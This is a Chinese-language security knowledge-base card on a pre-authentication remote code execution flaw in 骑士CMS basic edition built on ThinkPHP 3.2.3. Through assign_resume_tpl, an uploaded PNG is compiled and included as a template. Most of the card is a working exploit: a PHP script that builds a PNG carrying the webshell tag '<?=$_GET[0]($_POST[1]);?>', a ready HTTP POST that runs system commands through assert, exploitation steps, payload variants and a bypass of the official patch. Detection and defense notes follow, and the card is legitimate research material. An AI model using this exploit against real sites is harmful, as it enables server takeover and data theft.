---
id: web-php-framework-thinkphp32-parse-template-isfile-uploaded-image-rce
title: ThinkPHP 3.2.3 parseTemplate is_file 直返 + 模板路径可控：骑士CMS 基础版 assign_resume_tpl 把上传 PNG 当模板编译包含，二次渲染保留 PHP 标签前台 RCE
type: scenario
domain: web
path: web/php/framework
technique: thinkphp32-parse-template-isfile-uploaded-image-include-rce
tags:
- php
- thinkphp
- cms
- rce
- file-inclusion
- template
- image-upload
- png-render
cve: []
severity: critical
confidence: high
affected_versions: 骑士CMS人才系统 基础版（ThinkPHP 3.2.3）
status: verified
created: '2026-11-16'
updated: '2026-11-20'
verification:
  verified_by: verifier-V879
  verified_at: '2026-11-16T22:54:31+08:00'
  notes: 已对照原文与27张图（本卡涉图07-27）核对：TP3.2 基础版 APP_DEBUG=false 合并 runtime（图07-09）、BaseController assign_resume_tpl→fetch(tpl)（图10）、MODULE_DENY_LIST Common 仍可跨控制器调用（图11）、fetch/parseTemplate is_file 直返（图16-17）、loadTemplate file_get_contents+compiler+Storage::put（图20）、Storage::load extract+include（图21）、PNG 像素数组与 ajax 泄露路径（图22-24）、缓存文件中 PHP 标签保留（图25）均一致；版本标注「基础版（ThinkPHP 3.2.3）」与原文「基础版是通过 TP3.2.3 开发的」相符（截图源码目录为 74cms_Home_Setup_v6.0.20，未写入版本声明）。修正：PoC 请求方法 GET→POST（截图 HackBar 为 Enable POST）、去除 PHP 短标签误写的空格、把指向不存在卡 web-php-framework-qishicms-assign-resume-tpl-filename-log-include-rce 的链接改指既有 web-php-framework-thinkphp32-assign-filename-extract-overwrite-include；staging 与 knowledge 同步。未复现。2026-11-20 依另一篇骑士CMS 6.0 前台同类复现文章（assign_resume_tpl，图01-09）补充：纯 PHP 图片马不执行、需附带一个 CMS 模板标签（如 qscms:company_show）才能成功，可用 docx 等非图片类型承载并绕过图片过滤；入口可简化为 m=home&a=assign_resume_tpl、tpl 用 ../../ 相对穿越；官方补丁（去 E 报错 + is_file 判空）无效、临时修复为 tpl 字符黑名单；卡内已增补相应原理/变体/修复注意。
url: /docs/web/php/framework/web-php-framework-thinkphp32-parse-template-isfile-uploaded-image-rce/
draft: false
kb_aliases:
- 骑士CMS基础版前台RCE
- assign_resume_tpl 模板包含
- parseTemplate is_file 直返
- TP3.2 模板路径可控
- PNG 二次渲染图片马
- loadTemplate 缓存包含
---

## 一句话结论

骑士CMS基础版（TP3.2.3）的 `assign_resume_tpl($variable,$tpl)` 把用户可控的 `$tpl` 直接交给 `fetch()`；`View::fetch → parseTemplate($template)` 中 `if(is_file($template)) return $template;` 会把任何已存在文件（如上传的图片）原样当模板返回，`loadTemplate` 再读取该文件内容交给模板编译器写入缓存并 include——配合图片上传（用 PNG 像素数据+二次渲染保留 `<?=$_GET[0]($_POST[1]);?>` 标签，ajax 泄露存储路径），即可在前台未登录状态执行任意 PHP 代码。

## 原理

- **入口方法可被跨控制器调用**：`Application/Common/Controller/BaseController.class.php` 的 `assign_resume_tpl($variable,$tpl)` 遍历 `$variable` 逐个 `assign($key,$value)`，最后 `return $this->fetch($tpl)`；Common 模块虽在 MODULE_DENY_LIST 中，但 public 方法可经其它模块控制器（`m=home&c=AdvPersonal&a=assign_resume_tpl`）调用。
- **模板路径未校验**：`View::fetch()` 先 `$templateFile = $this->parseTemplate($templateFile);`，而 `parseTemplate($template='')` 的实现是 `if(is_file($template)){ return $template; }`——只要路径是存在的文件就原样返回，不检查是否位于模板目录、是否 `.html` 模板后缀。因此上传的图片文件也能作为“模板”。
- **任意文件被当模板编译并包含**：`Template::fetch` → `loadTemplate($templateFile)`：`is_file` 命中即 `file_get_contents($templateFile)` 取内容，经 `compiler()` 编译后 `Storage::put($tmplCacheFile, ...)` 写入模板缓存，随后 `Storage::load($tmplCacheFile, $this->tVar, ...)` 执行 `extract($vars, EXTR_OVERWRITE); include $tmplCacheFile;`。模板编译器保留原生 `<?php/<?=` 标签，上传图片里的 PHP 代码随缓存文件被 include 执行。
- **上传绕过二次渲染**：前台图片上传会对图片做二次渲染，直接追加的 PHP 会被破坏；原文用 `imagecreatetruecolor(32,32)` + 精心构造的像素值数组 `imagesetpixel` 后 `imagepng` 生成 PNG，使重新编码后的 IDAT 数据中仍保留 `<?=$_GET[0]($_POST[1]);?>`（PHP 标签，`$_GET[0]` 为函数名、`$_POST[1]` 为参数）。
- **纯 PHP 图片马在另一版本不生效，需混入模板标签**：骑士CMS 6.0 前台的同类复现（`?m=home&a=assign_resume_tpl`，`tpl` 指向简历照片上传路径）表明，仅含 `<?php phpinfo();?>` 的图片马被包含后不执行——原文解释为模板解析阶段并不直接解析原生 PHP 代码；在图片内容中再附带一个任意 CMS 模板标签（如 `<qscms:company_show 列表名="info" 企业id="$_GET['id']"/>`，编译后引用 `$_GET['id']`）后即可成功，最终 payload 为 PHP 代码 + 一个模板标签的组合。该版本图片上传有过滤，可改用 docx 等其它可上传类型承载同样内容，不影响包含结果。
- **路径获取**：修改简历处上传后页面有 ajax 请求拉取图片，响应 URL 暴露存储路径（如 `/data/upload/resume_img/2109/22/614b154744f06.png`）。
- **执行**：请求 `index.php?m=home&c=AdvPersonal&a=assign_resume_tpl&0=assert`，POST `variable[jiang]=123&tpl=./data/upload/resume_img/2109/22/614b154744f06.png&1=system('calc')`；模板缓存 include 后执行 `assert(system('calc'))`（原文计算器弹出），`$variable` 同时经 assign 进入 tVar（本链不依赖 `_filename` 覆盖）。

## 触发条件

- 骑士CMS人才系统 基础版（ThinkPHP 3.2.3），存在 `assign_resume_tpl` 这类把用户参数当模板路径的 public 方法且可经其它控制器调用。
- 模板引擎为 Think（默认，非 TMPL_ENGINE_TYPE=php 也可），模板缓存目录可写。
- 存在图片上传点且上传后会二次渲染但仍保留攻击者构造的压缩数据；存储路径可经 ajax/响应获取。
- PHP 进程可读上传文件，应用未对 `tpl` 做模板目录/后缀白名单限制。

## 利用步骤

1. 用给定像素数组生成含 PHP 标签的 PNG（见 PoC），上传到简历照片/作品处，从 ajax 响应取得存储路径。
2. 确认路径可直接访问且内容中 PHP 标签仍在（可下载查看 IHDR/IDAT 中的 `<?=`）。
3. 构造请求：`?m=home&c=AdvPersonal&a=assign_resume_tpl&0=assert`，POST `variable[jiang]=123&tpl=<上传文件相对路径>&1=system('calc')`。
4. `fetch` → `parseTemplate` 直返上传文件 → `loadTemplate` 编译写缓存 → `include` 缓存，命令执行；换 `1` 参数执行其它命令或写 shell。
5. 若目标对 `tpl` 前缀有限制，可试相对/绝对路径与目录穿越。

## PoC

```php
<?php
$p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
           0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
           0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
           0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
           0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
           0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
           0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
           0x66, 0x44, 0x50, 0x33);
$img = imagecreatetruecolor(32, 32);
for ($y = 0; $y < sizeof($p); $y += 3) {
   $color = imagecolorallocate($img, $p[$y], $p[$y+1], $p[$y+2]);
   imagesetpixel($img, round($y / 3), 0, $color);
}
imagepng($img, './1.png');
```

```http
POST /index.php?m=home&c=AdvPersonal&a=assign_resume_tpl&0=assert HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

variable[jiang]=123&tpl=./data/upload/resume_img/2109/22/614b154744f06.png&1=system('calc')
```

说明：生成脚本中的像素数组使 `imagepng` 重新压缩后 IDAT 仍包含 `<?=$_GET[0]($_POST[1]);?>`；上传后模板缓存文件内容形如 `<?php if(!defined('THINK_PATH')) exit();?>…PNG 数据…<?=$_GET[0]($_POST[1]);?>`。

## 变体与关联

- 同一 `assign_resume_tpl` 入口还存在 `_filename` 变量覆盖 + 日志投毒的包含链（该入口属通用 TP3.2 extract 覆盖手法的具体实例，由 [[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]] 覆盖，本篇未单独建卡）；本卡不走 `_filename`，而是控制 `$tpl` 模板路径 + 上传图片。
- [[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]]：TP3.2 `extract` 覆盖 include 目标；本卡利用 parseTemplate 的 is_file 直返与 loadTemplate 编译，sink 不同。
- [[web-php-file-inclusion-thinkphp-view-template]]：TP5.0.x `view()` 模板路径可控 + 图片马；本卡是 TP3.2 的 parseTemplate 版本，框架行为与 PoC 不同。
- [[web-php-framework-thinkphp32-show-fetch-content-eval-rce]]：同属 fetch/模板链的另一种控制点（内容而非文件路径）。
- 变体：可用其它上传点（头像、附件）保存的图片/文件作为模板；`<?=$_GET[0]($_POST[1]);?>` 可换成 `<?=eval($_POST[1]);?>` 等。
- 变体：6.0 前台复现直接用 `?m=home&a=assign_resume_tpl` 入口，`tpl=../../../../var/www/html/data/upload/resume_img/2011/13/xxx.jpg` 以相对穿越指向绝对路径的上传文件，`variable=1` 即可，无需借助其它控制器。
- 补丁绕过：官方修复只在 `assign_resume_tpl` 里先 `parseTemplate` 再 `if(!is_file($tpl_file)) return false;`，并把 `View::fetch` 的 `E()` 报错改为无参数调用——上传文件本就存在，`is_file` 恒真，补丁后仍能包含执行；原文给出的临时修复是对 `$tpl` 做字符黑名单（`\.\/|\.\.\/|:|%00|%0a|=|~|@|file|php|filter|resource`）后拒绝。
- 边界：`tpl` 被限制在模板目录/后缀白名单内、parseTemplate 校验扩展名、上传图片被完全重绘且破坏压缩数据、模板缓存目录不可写时失效。

## 检测与防御

- 检测：请求 `tpl` 指向 upload 目录或以图片后缀结尾、`0=`/`1=` 这类数字参数携带函数名与命令；模板缓存目录出现含 PNG 头/图片数据且夹带 PHP 标签的缓存文件；上传图片中出现 `<?php/<?=`。
- 防御：不要将用户输入直接作为模板路径传给 `fetch/display`，模板路径用白名单与固定目录；`parseTemplate/loadTemplate` 校验 `.html` 后缀与规范路径；上传图片强制重编码并剥离注释/异常块；模板缓存目录禁止 Web 访问并监控异常 `.php` 缓存；升级 ThinkPHP。
- 修复注意：仅去掉 `E()` 报错或在 `assign_resume_tpl` 内加 `is_file` 判空的官方补丁无效（上传文件存在即通过），必须对 `tpl` 做目录/后缀白名单或字符黑名单。
